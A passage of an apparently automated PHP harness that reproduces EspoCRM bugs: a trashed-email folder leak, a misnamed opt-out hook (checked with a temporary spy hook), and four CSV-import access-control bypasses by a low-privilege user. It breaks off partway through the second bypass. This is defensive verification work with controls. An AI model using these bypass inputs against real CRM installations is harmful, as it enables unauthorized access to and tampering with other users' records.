            SaveOption::CREATED_BY_ID => $emailUser->getId(),
        ]
    );

    $em->getRelation($activeGroupSentEmail, 'users')->relate($emailUser, [
        Email::USERS_COLUMN_IN_TRASH => false,
        Email::USERS_COLUMN_IN_ARCHIVE => false,
        Email::USERS_COLUMN_IS_READ => true,
    ]);

    // Authenticate as $emailUser in a fresh Application container.
    $userApp = reproBootAuthenticatedApp($applicationParams, $userName, $userPassword);
    $userContainer = $userApp->getContainer();

    /** @var ServiceContainer $serviceContainer */
    $serviceContainer = $userContainer->getByClass(ServiceContainer::class);
    $selectBuilderFactory = $userApp->getInjectableFactory()->create(SelectBuilderFactory::class);
    /** @var EntityManager $userEm */
    $userEm = $userContainer->getByClass(EntityManager::class);

    $emailService = $serviceContainer->getByClass(Email::class);

    // Query real `sent` folder.
    $sentParams = SearchParams::fromRaw([
        'where' => [
            [
                'type' => 'inFolder',
                'attribute' => 'folderId',
                'value' => Folder::SENT,
            ],
        ],
    ]);

    $sentResult = $emailService->find($sentParams);
    $sentIds = [];
    $sentSubjects = [];
    foreach ($sentResult->getCollection() as $e) {
        $sentIds[] = $e->getId();
        $sentSubjects[] = (string) $e->get('name');
    }

    $sentQuery = $selectBuilderFactory->create()
        ->from(Email::ENTITY_TYPE)
        ->withStrictAccessControl()
        ->withSearchParams($sentParams)
        ->withAdditionalApplierClassNameList([EmailMainApplier::class])
        ->build();
    $sentSql = $userEm->getQueryComposer()->compose($sentQuery);
    $sqlChecksGroupFolderIdForTrash = preg_match('/group_folder_id`?\s*(?:<>|!=)\s*\'Trash\'/i', $sentSql) === 1;

    // Query real `trash` folder to prove the target email genuinely resides in Trash.
    $trashParams = SearchParams::fromRaw([
        'where' => [
            [
                'type' => 'inFolder',
                'attribute' => 'folderId',
                'value' => Folder::TRASH,
            ],
        ],
    ]);

    $trashResult = $emailService->find($trashParams);
    $trashIds = [];
    foreach ($trashResult->getCollection() as $e) {
        $trashIds[] = $e->getId();
    }

    $controlInSent = in_array($activeSentEmail->getId(), $sentIds, true);
    $activeGroupControlInSent = in_array($activeGroupSentEmail->getId(), $sentIds, true);
    $trashedInTrash = in_array($trashedGroupSentEmail->getId(), $trashIds, true);
    $trashedLeakedInSent = in_array($trashedGroupSentEmail->getId(), $sentIds, true);

    if ($controlInSent && $activeGroupControlInSent && $trashedInTrash && $trashedLeakedInSent) {
        $status = 'REPRODUCED';
    } elseif ($controlInSent && $activeGroupControlInSent && $trashedInTrash && !$trashedLeakedInSent) {
        $status = 'FIXED';
    } else {
        $status = 'ERROR';
    }

    return [
        'bugId' => BUG_04_ID,
        'status' => $status,
        'expected' => 'Sent email in a GroupEmailFolder with groupStatusFolder=\'Trash\' must appear in '
            . 'folder=\'trash\' and be EXCLUDED from folder=\'sent\', while both non-trashed Sent controls '
            . '(plain and group-folder with groupStatusFolder=NULL) remain in folder=\'sent\'.',
        'actual' => sprintf(
            'folder=trash contains trashed email=%s; folder=sent returned %d record(s) [%s] '
            . '(activeControlInSent=%s, activeGroupControlInSent=%s, trashedGroupEmailInSent=%s).',
            $trashedInTrash ? 'YES' : 'NO',
            count($sentIds),
            implode(', ', $sentSubjects),
            $controlInSent ? 'YES' : 'NO',
            $activeGroupControlInSent ? 'YES' : 'NO',
            $trashedLeakedInSent ? 'YES (BUG)' : 'NO',
        ),
        'evidence' => [
            'userId' => $emailUser->getId(),
            'groupFolderId' => $groupFolder->getId(),
            'trashedGroupSentEmailId' => $trashedGroupSentEmail->getId(),
            'activeSentEmailId' => $activeSentEmail->getId(),
            'activeGroupSentEmailId' => $activeGroupSentEmail->getId(),
            'sentFolderReturnedIds' => $sentIds,
            'sentFolderReturnedSubjects' => $sentSubjects,
            'trashFolderReturnedIds' => $trashIds,
            'sqlChecksGroupFolderIdForTrash' => $sqlChecksGroupFolderIdForTrash,
            'sentFolderSql' => $sentSql,
        ],
        'sourceFile' => $sourceFile,
    ];
}

/**
 * BUG-05: TargetList\OptOutService::cancelOptOut() invokes
 * `$this->hookManager->process('TargetList', TargetList::ENTITY_TYPE, ...)` (hook name `'TargetList'`)
 * instead of `'afterCancelOptOut'`.
 *
 * @return array<string, mixed>
 */
function runBug05TargetListCancelOptOutWrongHookName(
    Application $setupApp,
    ApplicationParams $applicationParams,
    string $targetDir,
    string $adminUser,
    string $adminPassword,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_05_ID];

    $hookDir = $targetDir . DIRECTORY_SEPARATOR . 'custom' . DIRECTORY_SEPARATOR . 'Espo'
        . DIRECTORY_SEPARATOR . 'Custom' . DIRECTORY_SEPARATOR . 'Hooks' . DIRECTORY_SEPARATOR . 'TargetList';
    $hookFile = $hookDir . DIRECTORY_SEPARATOR . 'Bug05CancelOptOutSpy.php';
    $logFile = $targetDir . DIRECTORY_SEPARATOR . 'data' . DIRECTORY_SEPARATOR . 'repro-bug05-hooks.jsonl';

    $logFileExported = var_export($logFile, true);

    $spyHookCode = <<<PHP
<?php
declare(strict_types=1);

namespace Espo\Custom\Hooks\TargetList;

use Espo\ORM\Entity;

class Bug05CancelOptOutSpy
{
    /**
     * @param array<string, mixed> \$options
     * @param array<string, mixed> \$hookData
     */
    public function afterOptOut(Entity \$entity, array \$options = [], array \$hookData = []): void
    {
        file_put_contents(
            {$logFileExported},
            json_encode([
                'hookMethod' => 'afterOptOut',
                'entityId' => \$entity->getId(),
                'hookData' => \$hookData,
            ], JSON_UNESCAPED_SLASHES) . PHP_EOL,
            FILE_APPEND
        );
    }

    /**
     * @param array<string, mixed> \$options
     * @param array<string, mixed> \$hookData
     */
    public function afterCancelOptOut(Entity \$entity, array \$options = [], array \$hookData = []): void
    {
        file_put_contents(
            {$logFileExported},
            json_encode([
                'hookMethod' => 'afterCancelOptOut',
                'entityId' => \$entity->getId(),
                'hookData' => \$hookData,
            ], JSON_UNESCAPED_SLASHES) . PHP_EOL,
            FILE_APPEND
        );
    }

    /**
     * @param array<string, mixed> \$options
     * @param array<string, mixed> \$hookData
     */
    public function TargetList(Entity \$entity, array \$options = [], array \$hookData = []): void
    {
        file_put_contents(
            {$logFileExported},
            json_encode([
                'hookMethod' => 'TargetList',
                'entityId' => \$entity->getId(),
                'hookData' => \$hookData,
            ], JSON_UNESCAPED_SLASHES) . PHP_EOL,
            FILE_APPEND
        );
    }
}
PHP;

    /** @var ?DataManager $dataManager */
    $dataManager = null;

    try {
        if (!is_dir($hookDir) && !mkdir($hookDir, 0775, true) && !is_dir($hookDir)) {
            throw new RuntimeException("Could not create custom hook directory: {$hookDir}");
        }

        if (is_file($logFile)) {
            unlink($logFile);
        }

        if (file_put_contents($hookFile, $spyHookCode) === false) {
            throw new RuntimeException("Failed to write custom spy hook file: {$hookFile}");
        }

        if (function_exists('opcache_invalidate')) {
            @opcache_invalidate($hookFile, true);
        }

        // Explicitly load the generated custom hook class so Hook\DataProvider::readHookData()'s
        // get_class_methods() discovers it even if Composer uses an authoritative classmap.
        if (!class_exists('Espo\\Custom\\Hooks\\TargetList\\Bug05CancelOptOutSpy', false)) {
            require_once $hookFile;
        }

        /** @var DataManager $dataManager */
        $dataManager = $setupApp->getContainer()->getByClass(DataManager::class);

        // Clear EspoCRM cache so Hook\DataProvider scans custom/Espo/Custom/Hooks/TargetList/ fresh.
        $dataManager->clearCache();

        // Boot a fresh Application authenticated as admin so HookManager & DataProvider load our spy hook.
        $adminApp = reproBootAuthenticatedApp($applicationParams, $adminUser, $adminPassword);

        /** @var EntityManager $em */
        $em = $adminApp->getContainer()->getByClass(EntityManager::class);

        $targetList = $em->createEntity(TargetList::ENTITY_TYPE, [
            'name' => 'BUG05 OptOut Hook TargetList',
        ]);

        $contact = $em->createEntity(Contact::ENTITY_TYPE, [
            'firstName' => 'Bug05',
            'lastName' => 'OptOutContact',
        ]);

        $optOutService = $adminApp->getInjectableFactory()->create(OptOutService::class);

        // Step 1 (control): optOut() should relate Contact with optedOut=true and fire afterOptOut.
        $optOutService->optOut($targetList->getId(), Contact::ENTITY_TYPE, $contact->getId());

        $optedOutAfterOptOut = (bool) $em->getRelation($targetList, 'contacts')
            ->getColumnById($contact->getId(), 'optedOut');

        // Step 2 (target): cancelOptOut() updates optedOut=false and fires the hook on line 121.
        $optOutService->cancelOptOut($targetList->getId(), Contact::ENTITY_TYPE, $contact->getId());

        $optedOutAfterCancel = (bool) $em->getRelation($targetList, 'contacts')
            ->getColumnById($contact->getId(), 'optedOut');

        $invocations = [];
        if (is_file($logFile)) {
            $rawLines = file($logFile, FILE_IGNORE_NEW_LINES | FILE_SKIP_EMPTY_LINES);
            if (is_array($rawLines)) {
                foreach ($rawLines as $line) {
                    $decoded = json_decode($line, true);
                    if (is_array($decoded)) {
                        $invocations[] = $decoded;
                    }
                }
            }
        }

        $methodsInvoked = array_map(
            static fn (array $entry): string => (string) ($entry['hookMethod'] ?? ''),
            $invocations
        );

        $afterOptOutCalled = in_array('afterOptOut', $methodsInvoked, true);
        $afterCancelOptOutCalled = in_array('afterCancelOptOut', $methodsInvoked, true);
        $wrongTargetListMethodCalled = in_array('TargetList', $methodsInvoked, true);

        $dbLifecycleOk = $optedOutAfterOptOut === true && $optedOutAfterCancel === false;

        if ($dbLifecycleOk && $afterOptOutCalled && !$afterCancelOptOutCalled && $wrongTargetListMethodCalled) {
            $status = 'REPRODUCED';
        } elseif ($dbLifecycleOk && $afterOptOutCalled && $afterCancelOptOutCalled && !$wrongTargetListMethodCalled) {
            $status = 'FIXED';
        } else {
            $status = 'ERROR';
        }

        return [
            'bugId' => BUG_05_ID,
            'status' => $status,
            'expected' => 'OptOutService::optOut() invokes afterOptOut and OptOutService::cancelOptOut() '
                . 'invokes afterCancelOptOut (and NEVER invokes a hook method named \'TargetList\').',
            'actual' => sprintf(
                'DB optedOut transition: %s -> %s; custom TargetList spy hook methods invoked in order: [%s] '
                . '(afterOptOut=%s, afterCancelOptOut=%s, TargetList=%s).',
                $optedOutAfterOptOut ? 'true' : 'false',
                $optedOutAfterCancel ? 'true' : 'false',
                implode(', ', $methodsInvoked),
                $afterOptOutCalled ? 'YES' : 'NO',
                $afterCancelOptOutCalled ? 'YES' : 'NO',
                $wrongTargetListMethodCalled ? 'YES (BUG)' : 'NO',
            ),
            'evidence' => [
                'targetListId' => $targetList->getId(),
                'contactId' => $contact->getId(),
                'optedOutAfterOptOut' => $optedOutAfterOptOut,
                'optedOutAfterCancel' => $optedOutAfterCancel,
                'hookClass' => 'Espo\\Custom\\Hooks\\TargetList\\Bug05CancelOptOutSpy',
                'methodsInvoked' => $methodsInvoked,
                'invocations' => $invocations,
            ],
            'sourceFile' => $sourceFile,
        ];
    } finally {
        if (is_file($hookFile)) {
            @unlink($hookFile);
        }
        if (is_file($logFile)) {
            @unlink($logFile);
        }
        // Clear hooks cache after removing the temporary spy class so no dangling class reference remains.
        try {
            if ($dataManager === null) {
                $dataManager = $setupApp->getContainer()->getByClass(DataManager::class);
            }
            $dataManager->clearCache();
        } catch (Throwable) {
            // Best-effort cache hygiene.
        }
    }
}

/**
 * Helper to create a real CSV Import Attachment persisted in MariaDB + disk.
 */
function reproCreateCsvAttachment(EntityManager $em, string $name, string $csvContent): Attachment
{
    $attachment = $em->getRDBRepositoryByClass(Attachment::class)->getNew();
    $attachment
        ->setName($name)
        ->setType('text/csv')
        ->setRole(ImportTool::FILE_ROLE)
        ->setContents($csvContent);
    $em->saveEntity($attachment);

    return $attachment;
}

/**
 * BUG-06: CSV Import ACL bypasses across 4 real MariaDB vectors:
 *   (A) Note creation attached to an unreadable Account (checkEntityCreate + LinkCheck)
 *   (B) Cross-user Opportunity assignment despite assignmentPermission='no' (AssignmentChecker)
 *   (C) Synthetic multi-column emailAddress2 / phoneNumberMobile bypassing field edit='no'
 *   (D) Foreign attribute accountName resolving unreadable Account ID (processForeignAttribute read ACL)
 *
 * @return array<string, mixed>
 */
function runBug06ImportAclBypass(
    Application $setupApp,
    ApplicationParams $applicationParams,
): array {
    $sourceFile = BUG_SOURCE_FILES[BUG_06_ID];

    /** @var EntityManager $em */
    $em = $setupApp->getContainer()->getByClass(EntityManager::class);

    $password = 'QaBug06Pass!123';
    $fieldDataObj = json_decode(
        json_encode([
            Contact::ENTITY_TYPE => [
                'emailAddress' => [Table::ACTION_READ => Table::LEVEL_YES, Table::ACTION_EDIT => Table::LEVEL_NO],
                'phoneNumber' => [Table::ACTION_READ => Table::LEVEL_YES, Table::ACTION_EDIT => Table::LEVEL_NO],
            ],
        ], JSON_THROW_ON_ERROR),
        false,
        512,
        JSON_THROW_ON_ERROR
    );

    $lowPrivUser = reproCreateRegularUserWithRole(
        $setupApp,
        'repro_bug06_lowpriv',
        $password,
        [
            ImportEntity::ENTITY_TYPE => true,
            Account::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_NO,
                Table::ACTION_READ => Table::LEVEL_NO,
                Table::ACTION_EDIT => Table::LEVEL_NO,
                Table::ACTION_DELETE => Table::LEVEL_NO,
                Table::ACTION_STREAM => Table::LEVEL_NO,
            ],
            Opportunity::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_YES,
                Table::ACTION_READ => Table::LEVEL_OWN,
                Table::ACTION_EDIT => Table::LEVEL_OWN,
                Table::ACTION_DELETE => Table::LEVEL_NO,
            ],
            Contact::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_YES,
                Table::ACTION_READ => Table::LEVEL_OWN,
                Table::ACTION_EDIT => Table::LEVEL_OWN,
                Table::ACTION_DELETE => Table::LEVEL_NO,
            ],
        ],
        [
            'assignmentPermission' => Table::LEVEL_NO,
            Role::FIELD_FIELD_DATA => $fieldDataObj,
        ],
    );

    $victimUser = reproCreateRegularUserWithRole(
        $setupApp,
        'repro_bug06_victim',
        $password,
        [
            Opportunity::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_ALL,
            ],
        ],
    );

    // Authorized user with full Account/Contact/Opportunity create/read/edit/stream + assignmentPermission=all
    // (Note has acl=false and checks parent stream permission via Note\AccessChecker).
    $authorizedUser = reproCreateRegularUserWithRole(
        $setupApp,
        'repro_bug06_authorized',
        $password,
        [
            ImportEntity::ENTITY_TYPE => true,
            Account::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_YES,
                Table::ACTION_READ => Table::LEVEL_ALL,
                Table::ACTION_EDIT => Table::LEVEL_ALL,
                Table::ACTION_DELETE => Table::LEVEL_NO,
                Table::ACTION_STREAM => Table::LEVEL_ALL,
            ],
            Contact::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_YES,
                Table::ACTION_READ => Table::LEVEL_ALL,
                Table::ACTION_EDIT => Table::LEVEL_ALL,
                Table::ACTION_DELETE => Table::LEVEL_NO,
                Table::ACTION_STREAM => Table::LEVEL_ALL,
            ],
            Opportunity::ENTITY_TYPE => [
                Table::ACTION_CREATE => Table::LEVEL_YES,
                Table::ACTION_READ => Table::LEVEL_ALL,
                Table::ACTION_EDIT => Table::LEVEL_ALL,
                Table::ACTION_DELETE => Table::LEVEL_NO,
                Table::ACTION_STREAM => Table::LEVEL_ALL,
            ],
            User::ENTITY_TYPE => [
                Table::ACTION_READ => Table::LEVEL_ALL,
            ],
        ],
        [
            'assignmentPermission' => Table::LEVEL_ALL,
            'userPermission' => Table::LEVEL_ALL,
        ],
    );

    // Admin creates a secret Account that lowPrivUser has read=no, stream=no on.
    $secretAccountName = 'BUG06 Secret Admin Account';
    $secretAccount = $em->createEntity(Account::ENTITY_TYPE, [
        'name' => $secretAccountName,
        'assignedUserId' => $victimUser->getId(),
    ]);
    $secretAccountId = $secretAccount->getId();

    // Readable Account for the authorized positive controls (Note parent + Contact accountName lookup).
    $readableAccountName = 'BUG06 Authorized Readable Account';
    $readableAccount = $em->createEntity(Account::ENTITY_TYPE, [
        'name' => $readableAccountName,
        'assignedUserId' => $authorizedUser->getId(),
    ]);
    $readableAccountId = $readableAccount->getId();

    $userApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug06_lowpriv', $password);
    /** @var EntityManager $userEm */
    $userEm = $userApp->getContainer()->getByClass(EntityManager::class);
    /** @var User $loggedInUser */
    $loggedInUser = $userApp->getContainer()->getByClass(User::class);

    $authApp = reproBootAuthenticatedApp($applicationParams, 'repro_bug06_authorized', $password);
    /** @var EntityManager $authEm */
    $authEm = $authApp->getContainer()->getByClass(EntityManager::class);
    /** @var User $authLoggedInUser */
    $authLoggedInUser = $authApp->getContainer()->getByClass(User::class);

    // Positive control 0: lowPrivUser MUST be able to import a valid, self-assigned Contact row.
    $ctrlCsv = "firstName,lastName\nBug06Ctrl,Allowed\n";
    $ctrlAtt = reproCreateCsvAttachment($userEm, 'bug06-control.csv', $ctrlCsv);
    $ctrlResult = null;
    $ctrlErrorMsg = '';
    try {
        $importCtrl = $userApp->getInjectableFactory()->create(ImportTool::class);
        $importCtrl
            ->setUser($loggedInUser)
            ->setEntityType(Contact::ENTITY_TYPE)
            ->setParams(
                ImportParams::create()
                    ->withHeaderRow(true)
                    ->withDefaultValues(['assignedUserId' => $loggedInUser->getId()])
            )
            ->setAttachmentId($ctrlAtt->getId())
            ->setAttributeList(['firstName', 'lastName']);
        $ctrlResult = $importCtrl->run();
    } catch (Forbidden $e) {
        $ctrlErrorMsg = get_class($e) . ': ' . $e->getMessage();
    }
    $ctrlContact = $em->getRDBRepositoryByClass(Contact::class)
        ->where([
            'firstName' => 'Bug06Ctrl',
            'lastName' => 'Allowed',
        ])
        ->findOne();
    $ctrlCountCreated = $ctrlResult?->getCountCreated() ?? 0;
    $ctrlCountError = $ctrlResult?->getCountError() ?? 0;
    $lowPrivCtrlPassed = $ctrlErrorMsg === ''
        && $ctrlCountCreated === 1
        && $ctrlCountError === 0
        && $ctrlContact !== null;

    // Expanded positive controls using authorizedUser (prevents a blanket-deny fix from falsely reporting FIXED):
    // (Ctrl A) Authorized Note on readable Account.
    $authCtrlNoteCsv = "type,post,parentType,parentId\n"
        . "Post,BUG06Ctrl Authorized Note On Readable Account,Account,{$readableAccountId}\n";
    $authCtrlNoteAtt = reproCreateCsvAttachment($authEm, 'bug06-auth-ctrl-note.csv', $authCtrlNoteCsv);
    $authCtrlNoteResult = null;
    $authCtrlNoteErrorMsg = '';
    try {
        $authImportNote = $authApp->getInjectableFactory()->create(ImportTool::class);
        $authImportNote
            ->setUser($authLoggedInUser)
            ->setEntityType(Note::ENTITY_TYPE)
            ->setParams(ImportParams::create()->withHeaderRow(true))
            ->setAttachmentId($authCtrlNoteAtt->getId())
            ->setAttributeList(['type', 'post', 'parentType', 'parentId']);
        $authCtrlNoteResult = $authImportNote->run();
    } catch (Forbidden $e) {
        $authCtrlNoteErrorMsg = get_class($e) . ': ' . $e->getMessage();
    }
    $authCtrlCreatedNote = $em->getRDBRepository(Note::ENTITY_TYPE)
        ->where([
            'parentType' => Account::ENTITY_TYPE,
            'parentId' => $readableAccountId,
            'post' => 'BUG06Ctrl Authorized Note On Readable Account',
        ])
        ->findOne();
    $authCtrlNoteCountCreated = $authCtrlNoteResult?->getCountCreated() ?? 0;
    $authCtrlNoteCountError = $authCtrlNoteResult?->getCountError() ?? 0;
    $authCtrlNotePassed = $authCtrlNoteErrorMsg === ''
        && $authCtrlNoteCountCreated === 1
        && $authCtrlNoteCountError === 0
        && $authCtrlCreatedNote !== null;

    // (Ctrl B) Authorized Opportunity with cross-user assignedUserId (assignmentPermission=all).
    $authCtrlOppCsv = "name,amount,amountCurrency,assignedUserId,stage,closeDate\n"
        . "BUG06Ctrl Authorized Assigned Opp,2500,USD,{$victimUser->getId()},Prospecting,2026-12-31\n";
    $authCtrlOppAtt = reproCreateCsvAttachment($authEm, 'bug06-auth-ctrl-opp.csv', $authCtrlOppCsv);
    $authCtrlOppResult = null;
    $authCtrlOppErrorMsg = '';
    try {
        $authImportOpp = $authApp->getInjectableFactory()->create(ImportTool::class);
        $authImportOpp
            ->setUser($authLoggedInUser)
            ->setEntityType(Opportunity::ENTITY_TYPE)
            ->setParams(ImportParams::create()->withHeaderRow(true))
            ->setAttachmentId($authCtrlOppAtt->getId())
            ->setAttributeList(['name', 'amount', 'amountCurrency', 'assignedUserId', 'stage', 'closeDate']);
        $authCtrlOppResult = $authImportOpp->run();
    } catch (Forbidden $e) {
        $authCtrlOppErrorMsg = get_class($e) . ': ' . $e->getMessage();
    }
    $authCtrlCreatedOpp = $em->getRDBRepository(Opportunity::ENTITY_TYPE)
        ->where([
            'name' => 'BUG06Ctrl Authorized Assigned Opp',
            'assignedUserId' => $victimUser->getId(),
        ])
        ->findOne();
    $authCtrlOppCountCreated = $authCtrlOppResult?->getCountCreated() ?? 0;
    $authCtrlOppCountError = $authCtrlOppResult?->getCountError() ?? 0;
    $authCtrlOppPassed = $authCtrlOppErrorMsg === ''
        && $authCtrlOppCountCreated === 1
        && $authCtrlOppCountError === 0
        && $authCtrlCreatedOpp !== null;

    // (Ctrl C) Authorized Contact with synthetic emailAddress2 & phoneNumberMobile.
    $authCtrlSynthCsv = "firstName,lastName,emailAddress2,phoneNumberMobile\n"
        . "BUG06Ctrl,AuthorizedSynthField,authorized-bug06@example.test,+15558880006\n";
    $authCtrlSynthAtt = reproCreateCsvAttachment($authEm, 'bug06-auth-ctrl-synth.csv', $authCtrlSynthCsv);
    $authCtrlSynthResult = null;
    $authCtrlSynthErrorMsg = '';
    try {
        $authImportSynth = $authApp->getInjectableFactory()->create(ImportTool::class);
        $authImportSynth
            ->setUser($authLoggedInUser)
            ->setEntityType(Contact::ENTITY_TYPE)
            ->setParams(ImportParams::create()->withHeaderRow(true))
            ->setAttachmentId($authCtrlSynthAtt->getId())
            ->setAttributeList(['firstName', 'lastName', 'emailAddress2', 'phoneNumberMobile']);
        $authCtrlSynthResult = $authImportSynth->run();
    } catch (Forbidden $e) {
        $authCtrlSynthErrorMsg = get_class($e) . ': ' . $e->getMessage();
    }
    $authCtrlSynthContact = $em->getRDBRepositoryByClass(Contact::class)
        ->where(['lastName' => 'AuthorizedSynthField'])
        ->findOne();
    $authCtrlSynthEmailWritten = false;
    $authCtrlSynthPhoneWritten = false;
    if ($authCtrlSynthContact !== null) {
        $authCtrlSynthEmailCount = (int) $em->getSqlExecutor()
            ->execute(
                "SELECT COUNT(*) FROM entity_email_address WHERE entity_type = 'Contact' AND entity_id = '"
                . $authCtrlSynthContact->getId() . "' AND deleted = 0"
            )
            ->fetchColumn();
        $authCtrlSynthPhoneCount = (int) $em->getSqlExecutor()
            ->execute(
                "SELECT COUNT(*) FROM entity_phone_number WHERE entity_type = 'Contact' AND entity_id = '"
                . $authCtrlSynthContact->getId() . "' AND deleted = 0"
            )
            ->fetchColumn();
        $authCtrlSynthEmailWritten = $authCtrlSynthEmailCount > 0;
        $authCtrlSynthPhoneWritten = $authCtrlSynthPhoneCount > 0;
    }
    $authCtrlSynthCountCreated = $authCtrlSynthResult?->getCountCreated() ?? 0;
    $authCtrlSynthCountError = $authCtrlSynthResult?->getCountError() ?? 0;
    $authCtrlSynthPassed = $authCtrlSynthErrorMsg === ''
        && $authCtrlSynthCountCreated === 1
        && $authCtrlSynthCountError === 0
        && $authCtrlSynthContact !== null
        && $authCtrlSynthEmailWritten
        && $authCtrlSynthPhoneWritten;

    // (Ctrl D) Authorized Contact with foreign accountName lookup on readable Account.
    $authCtrlForeignCsv = "firstName,lastName,accountName\n"
        . "BUG06Ctrl,AuthorizedForeignLookup,{$readableAccountName}\n";
    $authCtrlForeignAtt = reproCreateCsvAttachment($authEm, 'bug06-auth-ctrl-foreign.csv', $authCtrlForeignCsv);
    $authCtrlForeignResult = null;
    $authCtrlForeignErrorMsg = '';
    try {
        $authImportForeign = $authApp->getInjectableFactory()->create(ImportTool::class);
        $authImportForeign
            ->setUser($authLoggedInUser)
            ->setEntityType(Contact::ENTITY_TYPE)
            ->setParams(ImportParams::create()->withHeaderRow(true))
            ->setAttachmentId($authCtrlForeignAtt->getId())
            ->setAttributeList(['firstName', 'lastName', 'accountName']);
        $authCtrlForeignResult = $authImportForeign->run();
    } catch (Forbidden $e) {
        $authCtrlForeignErrorMsg = get_class($e) . ': ' . $e->getMessage();
    }
    $authCtrlForeignContact = $em->getRDBRepositoryByClass(Contact::class)
        ->where(['lastName' => 'AuthorizedForeignLookup'])
        ->findOne();
    $authCtrlForeignLinkedAccountId = $authCtrlForeignContact?->get('accountId');
    $authCtrlForeignCountCreated = $authCtrlForeignResult?->getCountCreated() ?? 0;
    $authCtrlForeignCountError = $authCtrlForeignResult?->getCountError() ?? 0;
    $authCtrlForeignPassed = $authCtrlForeignErrorMsg === ''
        && $authCtrlForeignCountCreated === 1
        && $authCtrlForeignCountError === 0
        && $authCtrlForeignContact !== null
        && $authCtrlForeignLinkedAccountId === $readableAccountId;

    $positiveControlPassed = $lowPrivCtrlPassed
        && $authCtrlNotePassed
        && $authCtrlOppPassed
        && $authCtrlSynthPassed
        && $authCtrlForeignPassed;

    /**
     * Inspect an Import::run() outcome for a 1-row CSV (headerRow=true) to surface
     * unexpected crashes / failed imports / internal ImportErrors as ERROR.
     *
     * @return array{
     *     importId: ?string,
     *     importStatus: ?string,
     *     countCreated: int,
     *     countError: int,
     *     errorTypes: array<int, ?string>,
     *     unexpectedError: ?string,
     * }
     */
    $inspectImportRun = static function (?ImportResult $result, string $forbiddenMsg, string $vectorLabel) use ($em): array {
        if ($forbiddenMsg !== '') {
            return [
                'importId' => $result?->getId(),
                'importStatus' => null,
                'countCreated' => $result?->getCountCreated() ?? 0,
                'countError' => $result?->getCountError() ?? 0,
                'errorTypes' => [],
                'unexpectedError' => null,
            ];
        }

        if ($result === null) {
            return [
                'importId' => null,
                'importStatus' => null,
                'countCreated' => 0,
                'countError' => 0,
                'errorTypes' => [],
                'unexpectedError' => "{$vectorLabel}: Import::run() returned no result and threw no Forbidden.",
            ];
        }

        $importId = $result->getId();
        $countCreated = $result->getCountCreated();
        $countError = $result->getCountError();
        $importStatus = null;
        /** @var array<int, ?string> $errorTypes */
        $errorTypes = [];
        $unexpectedError = null;

        if ($importId !== null && $importId !== '') {
            $importEntity = $em->getRDBRepositoryByClass(ImportEntity::class)->getById($importId);
            $statusVal = $importEntity?->get('status');
            $importStatus = is_string($statusVal) ? $statusVal : null;

            if ($countError > 0) {
                $errorCollection = $em->getRDBRepositoryByClass(ImportError::class)
                    ->where(['importId' => $importId])
                    ->find();
                foreach ($errorCollection as $errEntity) {
                    $errorTypes[] = $errEntity->getType();
                }
            }
        }

        if ($importStatus === ImportEntity::STATUS_FAILED) {
            $unexpectedError = "{$vectorLabel}: Import status is Failed (unexpected crash during Import::run()).";
        } elseif ($countCreated + $countError !== 1) {
            $unexpectedError = sprintf(
                '%s: expected 1 processed row (created+error=1), got created=%d, error=%d.',
                $vectorLabel,
                $countCreated,
                $countError,
            );
        } elseif ($countError > 0) {
            if (count($errorTypes) !== $countError) {
                $unexpectedError = sprintf(
                    '%s: expected %d ImportError record(s) for countError=%d, found %d.',
                    $vectorLabel,
                    $countError,
                    $countError,
                    count($errorTypes),
                );
            } else {
                foreach ($errorTypes as $errType) {
                    if ($errType !== ImportError::TYPE_NO_ACCESS && $errType !== ImportError::TYPE_VALIDATION) {
                        $unexpectedError = sprintf(
                            '%s: unexpected ImportError type=%s (indicates internal exception rather than ACL/validation rejection).',
                            $vectorLabel,
                            $errType ?? 'null',
                        );
                        break;
                    }
                }
            }
        }

        return [
            'importId' => $importId,
            'importStatus' => $importStatus,
            'countCreated' => $countCreated,
            'countError' => $countError,
            'errorTypes' => $errorTypes,
            'unexpectedError' => $unexpectedError,
        ];
    };

    // Vector A: Low-priv user imports Note attached to unreadable Account.
    $noteCsv = "type,post,parentType,parentId\n"
        . "Post,BUG06 Unauthorized Note On Secret Account,Account,{$secretAccountId}\n";
    $noteAtt = reproCreateCsvAttachment($userEm, 'bug06-note.csv', $noteCsv);
    $resultA = null;
    $noteErrorMsg = '';
    try {
        $importA = $userApp->getInjectableFactory()->create(ImportTool::class);
        $importA
            ->setUser($loggedInUser)
            ->setEntityType(Note::ENTITY_TYPE)
            ->setParams(ImportParams::create()->withHeaderRow(true))
            ->setAttachmentId($noteAtt->getId())
            ->setAttributeList(['type', 'post', 'parentType', 'parentId']);
        $resultA = $importA->run();
    } catch (Forbidden $e) {
        $noteErrorMsg = get_class($e) . ': ' . $e->getMessage();
    }
    $inspectA = $inspectImportRun($resultA, $noteErrorMsg, 'VectorA');
    $createdNote = $em->getRDBRepository(Note::ENTITY_TYPE)
        ->where([
            'parentType' => Account::ENTITY_TYPE,
            'parentId' => $secretAccountId,
            'post' => 'BUG06 Unauthorized Note On Secret Account',
        ])
        ->findOne();
    $noteBypassed = $createdNote !== null;

    // Vector B: Low-priv user with assignmentPermission='no' imports Opportunity assigned to victimUser.
    $oppCsv = "name,amount,amountCurrency,assignedUserId,stage,closeDate\n"
        . "BUG06 Hijacked Assignment Opp,1000,USD,{$victimUser->getId()},Prospecting,2026-12-31\n";
    $oppAtt = reproCreateCsvAttachment($userEm, 'bug06-opp.csv', $oppCsv);
    $resultB = null;
    $assignErrorMsg = '';
    try {
        $importB = $userApp->getInjectableFactory()->create(ImportTool::class);
        $importB
            ->setUser($loggedInUser)
            ->setEntityType(Opportunity::ENTITY_TYPE)
            ->setParams(ImportParams::create()->withHeaderRow(true))
            ->setAttachmentId($oppAtt->getId())
            ->setAttributeList(['name', 'amount', 'amountCurrency', 'assignedUserId', 'stage', 'closeDate']);
        $resultB = $importB->run();
    } catch (Forbidden $e) {
        $assignErrorMsg = get_class($e) . ': ' . $e->getMessage();
    }
    $inspectB = $inspectImportRun($resultB, $assignErrorMsg, 'VectorB');
    $hijackedOpp = $em->getRDBRepository(Opportunity::ENTITY_TYPE)
        ->where([
